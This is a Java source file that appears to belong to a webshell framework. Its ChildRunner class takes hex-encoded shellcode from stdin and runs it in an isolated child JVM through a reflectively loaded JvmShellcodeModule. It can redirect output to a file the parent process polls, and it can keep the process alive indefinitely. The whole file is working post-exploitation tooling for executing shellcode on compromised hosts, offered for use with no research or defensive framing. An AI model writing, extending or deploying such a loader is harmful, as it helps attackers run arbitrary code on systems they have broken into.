package shells.plugins.java;

import java.io.ByteArrayOutputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.PrintStream;
import java.util.HashMap;
import java.util.Map;

/**
 * 子进程隔离模式的 runner（打包成 assets/childrunner.jar）。
 *
 * 父 JVM（JvmShellcodeModule）把 shellcode hex 从 stdin 喂进来，这里加载同 jar 内的
 * JvmShellcodeModule 在本进程执行；结果写到 out= 指定的文件（JDK 6 没有
 * ProcessBuilder.redirectOutput(File)，所以由子进程自己重定向 System.out/err）。
 *
 * capture=0：payload 直接写子进程的真实 stdout（父进程读取管道）。stage2 的临时文件
 * 回显在 payload 调 ExitProcess 时会随进程消失，peToShellcode 这类载荷就看不到输出。
 */
public class ChildRunner {
    public static void main(String[] args) throws Exception {
        boolean keep = false, debug = false;
        String outPath = null;
        for (int i = 0; i < args.length; i++) {
            if ("keep".equals(args[i])) keep = true;
            else if ("debug".equals(args[i])) debug = true;
            else if (args[i] != null && args[i].startsWith("out=")) outPath = args[i].substring(4);
        }
        if (outPath != null) {                     // write the report to a file the parent polls (JDK 6 friendly)
            PrintStream ps = new PrintStream(new FileOutputStream(outPath), true);
            System.setOut(ps);
            System.setErr(ps);
        }
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        InputStream in = System.in;
        byte[] buf = new byte[65536]; int n;
        while ((n = in.read(buf)) > 0) b.write(buf, 0, n);
        String hex = new String(b.toByteArray(), "US-ASCII").trim();
        Class<?> c = Class.forName("shells.payloads.java.modules.JvmShellcodeModule");
        Object m = c.newInstance();
        Map p = new HashMap();
        p.put("shellcode", hex);
        p.put("capture", "0");       // payload writes to the child's real stdout; parent drains the pipe
        if (debug) p.put("debug", "1");
        c.getMethod("setSession", Map.class).invoke(m, p);
        byte[] r = (byte[]) c.getMethod("execute").invoke(m);
        System.out.write(r);
        System.out.flush();
        if (keep) {
            System.out.print("\n[child-keepalive]\n");
            System.out.flush();
            while (true) { try { Thread.sleep(60000L); } catch (InterruptedException e) { } }
        }
    }
}
